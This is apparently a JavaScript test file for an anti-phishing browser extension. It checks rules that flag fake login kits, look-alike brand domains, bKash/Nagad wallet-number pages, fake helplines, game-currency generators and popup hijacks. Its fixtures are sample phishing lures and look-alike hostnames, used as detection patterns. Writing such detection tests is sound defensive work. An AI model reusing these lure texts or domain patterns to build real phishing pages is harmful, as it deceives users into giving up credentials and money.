  const en = D.fakeShopVerdict({ host: "iphone-sale-bd.online", text: "80% off. Only 3 left! Full payment in advance by bKash personal number 01812345678 (Send Money). Cash on delivery not available." }, INTEL);
  assert.equal(en.level, "warn");
});
test("R14: delivery charge in advance, merchant gateways and COD shops are left alone", () => {
  const none = (host, text) => assert.equal(D.fakeShopVerdict({ host, text }, INTEL).level, "none", text.slice(0, 40));
  none("handicraft-bd.com", "ডেলিভারি চার্জ ১২০ টাকা অগ্রিম বিকাশ পার্সোনাল 01712345678 নম্বরে সেন্ড মানি করুন। বাকি টাকা ক্যাশ অন ডেলিভারি।");
  none("www.rokomari.com", "৭০% ছাড়! ক্যাশ অন ডেলিভারি অথবা বিকাশ পেমেন্ট গেটওয়ে। অফার শেষ হবে 10:00:00");
  none("shop.example.com", "Pay by bKash merchant 01712345678. 80% off. Only 2 left.");
});

test("R11: social-login buttons are not a brand claim; 'Sign in with your Google Account' still is", () => {
  const base = { host: "shop.example.com.bd", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    secrets: [{ kind: "password", context: "password \n Password" }] };
  const v1 = D.assessPage({ ...base, titleText: "Shop – Login", fieldText: "Email \n Password \n Login with Facebook \n Sign in with Google \n Continue with Apple" }, BRANDS, INTEL);
  assert.equal(v1.level, "none", JSON.stringify(v1));
  const v2 = D.assessPage({ ...base, titleText: "Sign in - Google Accounts", fieldText: "Sign in with your Google Account \n Email \n Password" }, BRANDS, INTEL);
  assert.notEqual(v2.level, "none");
});
test("R11: a social-login row of bare provider names is not a brand claim (bilibili.com login pop-up)", () => {
  const base = { host: "www.bilibili.com", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    secrets: [{ kind: "password", context: "Password \n Please enter password" }] };
  const none = (titleText, fieldText) => { const v = D.assessPage({ ...base, host: "video.example.com", titleText, fieldText }, BRANDS, INTEL); assert.equal(v.level, "none", `${fieldText.slice(0, 60)} → ${JSON.stringify(v)}`); };
  // the exact text Chromium read next to bilibili's password box (2026-12-27)
  none("Shen Teng, Severus Snape, and the Quidditch match_Bilibili", "Scan QR Code to Login\n\nPlease use Bilibili client\n\nScan to log in or download the APP\n\nPassword login\nSMS Login\nAccount\nPassword\nForgot\nRegister\nLogin\nOther login methods\nGoogle\nFacebook\nWeChat\nWeibo\nQQ\n\nBy logging in or completing registration, you agree to User Agreement and Privacy Policy");
  none("Video site", "Email \n Password \n Or continue with \n Google \n Facebook \n Apple");
  none("Video site", "Username \n Password \n Log in with: Google / Facebook / Apple ID");
  none("Video site", "Username \n Password \n Other ways to sign in \n Facebook");
  none("Video site", "Username \n Password \n Social login: Google, Facebook or X");
  // bilibili's Chinese pop-up (2026-12-27) and other languages
  none("哔哩哔哩 (゜-゜)つロ 干杯~-bilibili", "扫描二维码登录\n\n密码登录\n短信登录\n账号\n密码\n忘记密码？\n注册\n登录\n其他方式登录\nGoogle\nFacebook\n微信登录\n微博登录\nQQ登录");
  none("ログイン", "メールアドレス \n パスワード \n 他の方法でログイン \n Google \n Facebook \n Apple");
  none("Iniciar sesión", "Correo \n Contraseña \n o continúa con \n Facebook \n Google");
  none("লগইন", "ইমেইল \n পাসওয়ার্ড \n অন্যভাবে লগইন \n Google \n Facebook");
  // kits still count: the brand named as the page's own, not as a button after a social-login cue
  const claim = (titleText, fieldText) => D.assessPage({ ...base, host: "secure-login-check.example.com", titleText, fieldText }, BRANDS, INTEL);
  assert.notEqual(claim("Log in to Facebook", "Email or phone \n Password \n Log in \n Forgotten password?").level, "none");
  assert.notEqual(claim("Facebook", "Email address or phone number \n Password").level, "none");
  assert.notEqual(claim("Account login", "Facebook \n Email or phone \n Password \n Other login methods \n Google").level, "none");
});
test("R11: a brand the visitor searched for (echoed in a search page's title) is not the site's claim", () => {
  const base = { host: "search.bilibili.com", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    secrets: [{ kind: "password", context: "Password" }], fieldText: "Account \n Password \n Login" };
  // bilibili search for "instagram" with the login pop-up open (2026-12-27)
  assert.equal(D.assessPage({ ...base, titleText: "instagram-哔哩哔哩_bilibili", searchTerms: ["instagram"] }, BRANDS, INTEL).level, "none");
  assert.equal(D.assessPage({ ...base, titleText: "facebook login - Search results", searchTerms: ["facebook login"] }, BRANDS, INTEL).level, "none");
  // without the search parameter the same title is still a (weak) claim
  assert.notEqual(D.assessPage({ ...base, titleText: "instagram-哔哩哔哩_bilibili" }, BRANDS, INTEL).level, "none");
  // a kit cannot hide behind ?q=: the stronger checks (risky host, look-alike) still see the full title
  const kit = D.assessPage({ ...base, host: "fb-verify.pages.dev", titleText: "Facebook", searchTerms: ["facebook"] }, BRANDS, INTEL);
  assert.equal(kit.level, "block", JSON.stringify(kit));
});
test("R11: a page that names its own site is that site; another brand on it is not a claim (PhreshPhish benign FPs)", () => {
  const pw = { protocol: "https:", hasCredentialField: true, hasPasswordField: true, secrets: [{ kind: "password", context: "Password" }] };
  const quiet = [
    // payment badge on a magazine with a sign-in box
    { host: "www.consumerreports.org", titleText: "The Best and Worst Energy Bars - Consumer Reports paypal", fieldText: "Sign In Account Information \n Password",
      selfText: "The Best and Worst Energy Bars - Consumer Reports \n The Best and Worst Energy Bars" },
    // webmail login with an "set up Terra Mail in Outlook" help line
    { host: "mail.terra.com.br", titleText: "Login Acesse seu e-mail Terra", fieldText: "E-mail \n Senha \n Assista ao tutorial de como configurar seu Terra Mail no Outlook.",
      selfText: "Login \n Acesse seu e-mail Terra" },
    // acronym: a contact form with a "Facebook" profile field
    { host: "bcan.org", titleText: "Bladder Cancer Survival Rate – Bladder Cancer Advocacy Network Facebook", fieldText: "First \n Last \n Email (Required) \n Facebook",
      selfText: "Bladder Cancer Survival Rate and Prognosis – Bladder Cancer Advocacy Network" },
    // words in another order than the domain
    { host: "www.unitedwaychestercounty.org", titleText: "Chester County United Way - Live United", fieldText: "Email \n Password \n Twitter",
      selfText: "Chester County United Way - Live United" },
    // social login list on the site's own sign-in page
    { host: "www.bigmarker.com", titleText: "Log in to your BigMarker Account Facebook-default", fieldText: "Email \n Password",
      selfText: "Log in to your BigMarker Account" },
  ];
  for (const p of quiet) {
    const v = D.assessPage({ ...pw, ...p }, BRANDS, INTEL);
    assert.equal(v.level, "none", `${p.host}: ${JSON.stringify(v)}`);
  }
  const loud = [
    // a kit's domain made of generic words does not "name itself"
    { host: "secure-account-verify.com", titleText: "Log in to Facebook", fieldText: "Email or phone \n Password", selfText: "Secure Account Verify | Log in to Facebook" },
    // a kit on a hacked site keeps the brand's title, not the site's
    { host: "bcan.org", titleText: "Log in to Facebook", fieldText: "Email or phone \n Password", selfText: "Log in to Facebook" },
    // the site's own name containing the brand is impersonation, not self-naming
    { host: "outlookwebmail-help.com", titleText: "Outlook Web Access", fieldText: "Email \n Password", selfText: "Outlookwebmail Help - Outlook Web Access" },
  ];
  for (const p of loud) {
    const v = D.assessPage({ ...pw, ...p }, BRANDS, INTEL);
    assert.notEqual(v.level, "none", `${p.host}: ${JSON.stringify(v)}`);
  }
  // a free-hosting tenant picks its own name: never "self-named"
  const tenant = D.assessPage({ ...pw, host: "johnsbakery.pages.dev", titleText: "Facebook login", fieldText: "Password", selfText: "Johns Bakery" }, BRANDS, INTEL);
  assert.equal(tenant.level, "block", JSON.stringify(tenant));
});
test("R17: an 'official site' page for a brand on a free host warns even without a form (FreeDrain-style SEO pages)", () => {
  const at = (host, selfText) => D.assessPage({ host, protocol: "https:", titleText: selfText, selfText, hasCredentialField: false }, BRANDS, INTEL);
  for (const [host, t, brand] of [
    ["eng-trezr-suite.pages.dev", "Official Site® | Trezor Suite® | Getting Started", "trezor"],
    ["my-ledger.pages.dev", "Ledger Live Login | Secure Access to Your Ledger Wallet", "ledger"],
    ["ledgercostartt.blogspot.ch", "ledger.com/start – Official Guide to Secure Ledger Wallet Setup", "ledger"],   // Blogger country domain
    ["coinbase-help-desk.gitbook.io", "Coinbase Login | Official Site®", "coinbase"],
  ]) {
    const v = at(host, t);
    assert.equal(v.rule, "R17", `${host}: ${JSON.stringify(v)}`);
    assert.equal(v.level, "warn");
    assert.equal(v.brand.id, brand);
  }
  for (const [host, t] of [
    ["johnblog.blogspot.com", "My review of the Trezor Model T"],           // a mention, no "official" claim
    ["acme.github.io", "Acme docs – Sign in with Google"],                  // social sign-in is not a claim
    ["mycompany.pages.dev", "Official site of MyCompany"],                  // no protected brand
    ["trezor.io", "Trezor Suite – Official"],                               // the brand itself
    ["books.example.com", "General Ledger login – Official"],               // "ledger" alone is a word
    ["shop.example.com", "Official Trezor reseller – Sign in"],             // not a free host
  ]) {
    const v = at(host, t);
    assert.equal(v.level, "none", `${host}: ${JSON.stringify(v)}`);
  }
});
test("R11 typo-squat: 'tresorit' (cloud storage) is not a Trezor look-alike", () => {
  const v = D.assessPage({ host: "web.tresorit.com", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    titleText: "Tresorit – Log in", selfText: "Tresorit – Log in", fieldText: "Email \n Password", secrets: [{ kind: "password", context: "Password" }] }, BRANDS, INTEL);
  assert.equal(v.level, "none", JSON.stringify(v));
});
test("R6: mygov.bd (a2i citizen services) is an official government portal", () => {
  const v = D.assessPage({ host: "apostille.mygov.bd", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    titleText: "Log in - Apostile গণপ্রজাতন্ত্রী বাংলাদেশ সরকার", fieldText: "Password", secrets: [{ kind: "password", context: "Password" }] }, BRANDS, INTEL);
  assert.equal(v.level, "none", JSON.stringify(v));
});
test("brand claims: a contact e-mail address is not a Gmail claim", () => {
  const v = D.assessPage({ host: "shop.example.com.bd", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    titleText: "Spare parts – Shop", fieldText: "Username \n Password \n Contact: shopbd@gmail.com", secrets: [{ kind: "password", context: "Password" }] }, BRANDS, INTEL);
  assert.equal(v.level, "none", JSON.stringify(v));
});
test("brand claims: a 'WhatsApp: +880…' contact line is not a claim; a WhatsApp number + OTP form is", () => {
  const base = { host: "shop.example.com.bd", protocol: "https:", hasCredentialField: true, hasPasswordField: true, secrets: [{ kind: "password", context: "Password" }] };
  assert.equal(D.assessPage({ ...base, titleText: "Spare parts – Shop", fieldText: "Username \n Password \n 📞 WhatsApp: +8801845952810" }, BRANDS, INTEL).level, "none");
  const v = D.assessPage({ ...base, titleText: "Verify your WhatsApp account", fieldText: "WhatsApp number \n Verification code", secrets: [{ kind: "otp", context: "WhatsApp verification code" }] }, BRANDS, INTEL);
  assert.notEqual(v.level, "none", JSON.stringify(v));
});
test("brand claims: 'Shop on Facebook' / 'Follow us on Instagram' social links are not a claim", () => {
  const v = D.assessPage({ host: "shop.example.com.bd", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    titleText: "ePharma | Medicines", fieldText: "Username \n Password \n ePharma on Facebook | Follow us on Instagram", secrets: [{ kind: "password", context: "Password" }] }, BRANDS, INTEL);
  assert.equal(v.level, "none", JSON.stringify(v));
  const kit = D.assessPage({ host: "fb-verify.example.com", protocol: "https:", hasCredentialField: true, hasPasswordField: true,
    titleText: "Log in to Facebook", fieldText: "Email or phone \n Password", secrets: [{ kind: "password", context: "Password" }] }, BRANDS, INTEL);
  assert.notEqual(kit.level, "none");
});

test("social-login buttons in five languages are not a brand claim; a kit's own heading still is", () => {
  for (const t of ["Continue with Facebook", "使用 Google 登录", "通过 Apple 登录", "Googleでログイン", "Appleでサインイン",
    "Google로 계속하기", "Facebook으로 계속하기", "Google দিয়ে চালিয়ে যান",
    "Facebookアカウントのみでログインされている方へ", "Facebookログイン連携は終了予定です"]) {   // nicovideo.jp notice
    assert.ok(D.isSocialLoginText(t), t);
    assert.deepEqual(D.brandClaims(t, BRANDS).map((b) => b.id), [], t);
  }
  // the particle decides: に / 에 / -এ / a leading 登录 is a kit heading ("log in TO Facebook")
  for (const t of ["登录 Facebook", "Facebookにログイン", "Facebook - ログインまたは登録", "Facebook에 로그인", "Facebook-এ লগ ইন করুন", "Log in to Facebook"]) {
    assert.equal(D.isSocialLoginText(t), false, t);
    assert.deepEqual(D.brandClaims(t, BRANDS).map((b) => b.id), ["facebook"], t);
  }
});

test("popupVerdict: real outbound links are never blocked (redirectors, new-tab links); ad tricks still are", () => {
  const v = (o) => D.popupVerdict({ opens: 0, href: "", ...o });
  // YouTube description → Play Store / App Store through youtube.com/redirect (FP, 2026-12-27)
  const yt = "https://www.youtube.com/redirect?event=video_description&q=https%3A%2F%2Fplay.google.com%2Fstore%2Fapps%2Fdetails%3Fid%3Dcom.bvnews24&v=1";
  assert.equal(v({ pageHost: "www.youtube.com", url: "https://play.google.com/store/apps/details?id=com.bvnews24", kind: "link", href: yt }).block, false);
  assert.equal(v({ pageHost: "mail.google.com", url: "https://example.org/a", kind: "link", href: "https://www.google.com/url?q=https://example.org/a" }).block, false);
  assert.equal(v({ pageHost: "www.facebook.com", url: "https://news.example.com/x", kind: "link", href: "https://l.facebook.com/l.php?u=https%3A%2F%2Fnews.example.com%2Fx" }).block, false);
  assert.equal(v({ pageHost: "vk.com", url: "https://shop.example.net/", kind: "link", href: "https://vk.com/away.php?to=https%3A%2F%2Fshop.example.net%2F" }).block, false);
  // t.co / bit.ly style: the address is not readable, but the link itself opens a new tab
  assert.equal(v({ pageHost: "x.com", url: "https://blog.example.org/post", kind: "link", href: "https://t.co/abc123", newTab: true }).reason, "link-new-tab");
  // a script adding another site's tab inside a new-tab link's (uncancelled) click: blocked
  assert.equal(v({ pageHost: "movies.example.com", url: "https://ads.example.net/go", kind: "link", href: "https://www.imdb-example.dev/t", newTab: true, linkOpensToo: true }).reason, "extra-tab");
  // the link's own tab is never closed as "the second tab"
  assert.equal(v({ pageHost: "news.example", url: "https://site.example.org/a", kind: "link", href: "https://site.example.org/a", newTab: true, opens: 1 }).block, false);
  // still blocked: a same-tab link and a script opening another site; extra tabs; click-anywhere
  assert.equal(v({ pageHost: "movies.example.com", url: "https://ads.example.net/go", kind: "link", href: "https://movies.example.com/film/2" }).reason, "hijacked-link");
  assert.equal(v({ pageHost: "movies.example.com", url: "https://ads.example.net/go", kind: "link", href: "https://t.co/x", newTab: true, opens: 1 }).reason, "second-tab");
  assert.equal(v({ pageHost: "movies.example.com", url: "https://ads.example.net/go", kind: "none" }).reason, "click-anywhere");
  // a destination name inside a same-site path is not a redirector unless it is the address
  assert.equal(v({ pageHost: "movies.example.com", url: "https://ads.example.net/go", kind: "link", href: "https://movies.example.com/film/ads-example-net" }).reason, "hijacked-link");
});

test("R11: a brand's second domain reached from its official site is not blocked; the same page reached from elsewhere still is", () => {
  const at = (host, referrerHost) => D.assessPage({ host, referrerHost, protocol: "https:", hasCredentialField: true, hasPasswordField: true, secrets: ["password"],
    titleText: "Internet Banking Login", selfText: "Internet Banking", fieldText: "User ID\nPassword", pageText: "" }, BRANDS, INTEL);
  assert.equal(at("jbone.janatabank-bd.com", "").level, "none");                            // now a listed official domain
  assert.equal(at("login.janatabank-verify.com", "www.jb.com.bd").reason, "linked-from-official");
  assert.equal(at("login.janatabank-verify.com", "").level, "block");                        // typed / linked from a message
  assert.equal(at("login.janatabank-verify.com", "evil.example").level, "block");
});

test("P3: an institution site redirecting by itself to an unrelated site warns; SSO, gov portals, gateways and ordinary sites do not", () => {
  const v = (from, to) => D.autoRedirectVerdict({ pageHost: from, url: to }, INTEL, BRANDS);
  for (const [from, to] of [["www.mofa.gov.bd", "https://jitbet88.com/"], ["college.edu.bd", "https://update-chrome.xyz/"], ["du.ac.bd", "https://bet-bd.top/x"], ["www.cdc.gov", "https://casino.example/"]]) {
    const r = v(from, to);
    assert.equal(r.level, "warn", `${from} -> ${to}`); assert.equal(r.rule, "P3"); assert.equal(r.token, new URL(to).hostname);
  }
  for (const [from, to] of [
    ["du.ac.bd", "https://login.microsoftonline.com/common"],      // university SSO
    ["du.ac.bd", "https://accounts.google.com/o/oauth2"],
    ["www.bangladesh.gov.bd", "https://alljobs.teletalk.com.bd/"], // verified gov portal
    ["x.gov.bd", "https://securepay.sslcommerz.com/"],             // licensed gateway
    ["x.gov.bd", "https://www.dshe.gov.bd/"],                      // institution to institution
    ["www.x.gov.bd", "https://x.gov.bd/home"],                     // same site
    ["example.com", "https://bet.example/"],                       // not an institution: never held
    ["x.gov.bd", "javascript:void(0)"],
  ]) assert.equal(v(from, to).level, "none", `${from} -> ${to}`);
  assert.equal(D.isInstitution("company.co.bd"), false); assert.equal(D.isInstitution("google.com"), false);
});

test("Webmail on a free host or IPFS blocks; the organisation's own webmail does not (CIRT 2025: fake Zimbra on Weebly)", () => {
  const at = (o) => D.assessPage({ protocol: "https:", hasCredentialField: true, hasPasswordField: true, secrets: ["password"], fieldText: "Username\nPassword", pageText: "", ...o }, BRANDS, INTEL);
  for (const [host, path, title, platform] of [
    ["mofa-gov-bd.weebly.com", "/", "Zimbra Web Client Sign In", "weebly.com"],
    ["ipfs.io", "/ipfs/bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi", "Roundcube Webmail :: Welcome", "IPFS"],
    ["bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi.ipfs.dweb.link", "/", "Zimbra Web Client Sign In", null],
  ]) {
    const v = at({ host, path, titleText: title, selfText: title });
    assert.equal(v.level, "block", `${host}: ${JSON.stringify(v)}`);
    assert.equal(v.reason, "webmail-on-free-host");
    if (platform) assert.equal(v.token, platform);
  }
  for (const [host, path, title] of [
    ["mail.mofa.gov.bd", "/", "Zimbra Web Client Sign In"],     // the organisation's own server
    ["webmail.example.ac.bd", "/", "Roundcube Webmail :: Welcome"],
    ["ipfs.io", "/docs/", "Roundcube Webmail :: Welcome"],       // not an /ipfs/ path
  ]) {
    const v = at({ host, path, titleText: title, selfText: title });
    assert.notEqual(v.reason, "webmail-on-free-host", `${host}: ${JSON.stringify(v)}`);
    assert.notEqual(v.level, "block", `${host}: ${JSON.stringify(v)}`);
  }
});

test("R2 identity: a page presenting itself as bKash/Nagad asking the wallet number warns; payment options, gateways and TrxID forms do not (owner policy 2026-12-27)", () => {
  const at = (o) => D.assessPage({ protocol: "https:", hasCredentialField: false, hasPhoneField: true, secrets: [], titleText: o.self, fieldText: "", pageText: "", ...o }, BRANDS, INTEL);
  for (const [host, self, fields, brand] of [
    ["pay-secure-bd.com", "bKash Payment Gateway", "bKash Account Number", "bkash"],
    ["bkash-cashback.xyz-pay.com", "bKash Payment", "Your bKash account number", "bkash"],
    ["nagad-offer.com", "Nagad | ক্যাশব্যাক অফার", "আপনার নগদ একাউন্ট নম্বর", "nagad"],
  ]) {
    const v = at({ host, selfText: self, fieldText: fields });
    assert.equal(v.level, "warn", `${host}: ${JSON.stringify(v)}`);
    assert.equal(v.reason, "mfs-identity-wrong-origin"); assert.equal(v.brand.id, brand);
  }
  for (const [host, self, fields] of [
    ["payment.bkash.com", "bKash Payment", "Your bKash account number"],              // the real checkout
    ["securepay.sslcommerz.com", "bKash Payment", "bKash account number"],          // licensed gateway
    ["jitbet88.com", "Deposit | JitBet88", "bKash number\nAmount"],                 // betting site: MFS as a payment option
    ["jitbet88.com", "bKash Deposit - JitBet88", "bKash number\nAmount"],           // its own name in the title
    ["rupkotha-fashion.com", "bKash Payment", "bKash number you paid from\nTransaction ID (TrxID)"],   // manual send-money proof
    ["techbd.blog", "How to use bKash — TechBD", "Phone number"],                   // an article
  ]) assert.equal(at({ host, selfText: self, fieldText: fields }).level, "none", `${host} ${self}`);
});

test("R18: a brand look-alike tenant on a free host warns before any form; blogs, other companies and official sites stay quiet", () => {
  const at = (o) => D.assessPage({ protocol: "https:", hasCredentialField: false, secrets: [], fieldText: "", pageText: "", ...o, selfText: o.titleText }, BRANDS, INTEL);
  for (const [host, title, brand] of [
    ["metamask-wallet-help.webflow.io", "MetaMask Wallet Support", "metamask"],
    ["coinbse-verify.pages.dev", "Coinbase account verification", "coinbase"],
    ["dhl-redelivery.vercel.app", "DHL | Confirm your address", "dhl"],
  ]) {
    const v = at({ host, titleText: title });
    assert.equal(v.rule, "R18", `${host}: ${JSON.stringify(v)}`);
    assert.equal(v.level, "warn");
    assert.equal(v.brand.id, brand);
  }
  for (const [host, title] of [
    ["facebook-tips.blogspot.com", "Facebook marketing tips"],   // a blog topic, no account word
    ["dhl-fans.pages.dev", "Delivery stories"],                  // the page does not name DHL
    ["metamask.io", "MetaMask Wallet Support"],                  // official
    ["coinbase-news.example.com", "Coinbase account news"],      // not a free host / risky TLD
  ]) {
    const v = at({ host, titleText: title });
    assert.notEqual(v.rule, "R18", `${host}: ${JSON.stringify(v)}`);
  }
});

test("Brand tokens: short names match only as a whole host label and only when the page names the brand", () => {
  assert.equal(assess({ host: "dhl-track.top", titleText: "DHL Express tracking" }).level, "block");
  assert.equal(assess({ host: "irs-refund-2026.com", titleText: "IRS.gov refund status" }).brand.id, "irs");
  for (const [host, title] of [
    ["ups.edu.ec", "Universidad Politecnica Salesiana"],
    ["chase-fitness.com", "Chase Fitness Members"],
    ["madhlab.com", "DHL shipping quote"],            // "dhl" inside a word is not the label
    ["attendance-portal.com", "Staff login"],
  ]) {
    const v = assess({ host, titleText: title });
    assert.notEqual(v.level, "block", `${host}: ${JSON.stringify(v)}`);
  }
  // noTypo: naver's one-letter neighbours are ordinary words
  assert.notEqual(assess({ host: "never-again.com", titleText: "Login" }).level, "block");
  assert.equal(assess({ host: "nid-naver.com", titleText: "NAVER" }).level, "block");
  // related: other companies with the brand's word
  assert.notEqual(assess({ host: "robinhood.org", titleText: "Robin Hood login" }).level, "block");
  assert.notEqual(assess({ host: "publish-p1-e2.adobeaemcloud.com", titleText: "Acme login" }).level, "block");
});

test("R19 game generator: free currency + verification / login warns; real top-up shops and guides do not", () => {
  for (const [text, pw] of [
    ["Free Fire Diamond Generator - get unlimited diamonds. Enter Player ID. Human verification required", false],
    ["Free Robux generator 2026. Enter username. Complete one offer to unlock", false],
    ["PUBG UC hack free UC. Login with Facebook to receive", true],
    ["ফ্রি ফায়ার ফ্রিতে ডায়মন্ড নিন! প্লেয়ার আইডি দিন। Verify you are human", false],
  ]) assert.equal(D.gameGeneratorVerdict({ text, hasPasswordField: pw }).level, "warn", text);
  for (const text of [
    "Free Fire Diamond Top Up BD - 100 diamonds 80 Tk. Pay with bKash. Enter Player ID",
    "Roblox game guide: how to earn robux legally",
    "Free Fire tournament results and best skins this season",
    "Unlimited robux generator? Our article explains why they are scams",   // no locker / login
  ]) assert.equal(D.gameGeneratorVerdict({ text }).level, "none", text);
});

test("R20 fake helpline: an MFS 'customer care' mobile number off the brand's site warns; official, short codes, agents do not", () => {
  const at = (host, selfText, text) => D.fakeHelplineVerdict({ host, selfText, text }, BRANDS, INTEL);
  const v = at("bkash-help.blogspot.com", "bKash Customer Care Number", "bKash customer care number: 01712345678. Call now");
  assert.equal(v.level, "warn"); assert.equal(v.brand.id, "bkash"); assert.equal(v.token, "01712345678");
  assert.equal(at("nagad-support.pages.dev", "Nagad হেল্পলাইন", "Nagad হেল্পলাইন নম্বর ০১৮১২৩৪৫৬৭৮").level, "warn");
  for (const [host, self, text] of [
    ["bkash.com", "bKash Customer Care", "customer care 01712345678"],
    ["news.example.com", "bKash customer care number", "bKash helpline 16247. Never share your PIN."],
    ["shop.example.com", "bKash agent list", "bKash customer care agent number 01712345678"],
    ["mystore.com.bd", "My Store", "customer care 01712345678 pay by bKash"],
  ]) assert.equal(at(host, self, text).level, "none", host);
});

// Other companies' real domains that only LOOK like a brand (found by running the look-alike rule over
// ~39k popular domains). R11 blocks a look-alike host with a password field, so these would be
// blocked logins. Real spellings attackers use must still match.
test("look-alike: other companies' clouds are not Apple, medex is not FedEx; lcloud still is", () => {
  const D = require("../src/shared/detect.js"), B = require("../src/shared/brands.js");
  const flagged = (h) => { const r = D.brandLookalike(h, B.BRANDS); return r && r.reason !== "official" && r.reason !== "token" ? r.brand.id : null; };
  for (const h of ["pcloud.com", "qcloud.com", "ucloud.cn", "hicloud.com", "id.huaweicloud.com", "forticloud.com", "medex.com.bd",
                   "login.microsoftonline.us", "portal.office365.us"]) assert.equal(flagged(h), null, h);
  for (const [h, b] of [["lcloud-maps-login.com", "apple"], ["icloud-verify.top", "apple"], ["fedex-track.xyz", "fedex"],
                        ["x1.obs.na-mexico-1.myhuaweicloud.com", "apple"], ["microsoftonline-us.top", "microsoft"]]) assert.equal(flagged(h), b, h);
});

test("config.merge: every remote kill switch the content script reads (ML1, CT1, R8, R15, R16) is accepted", () => {
  const ids = ["ML1", "CT1", "R8", "R15", "R16"];
  assert.deepEqual(CFG.merge(INTEL, { version: "v3", disabledRules: ids }).disabledRules, ids);
  const used = new Set([...require("fs").readFileSync(require("path").join(__dirname, "../src/content/content.js"), "utf8")
    .matchAll(/disabledRules\) \|\| \[\]\)\.includes\("([A-Z0-9]+)"\)/g)].map((x) => x[1]));
  for (const id of used) assert.ok(CFG.RULES.includes(id), `content.js reads kill switch ${id} but config drops it`);
});
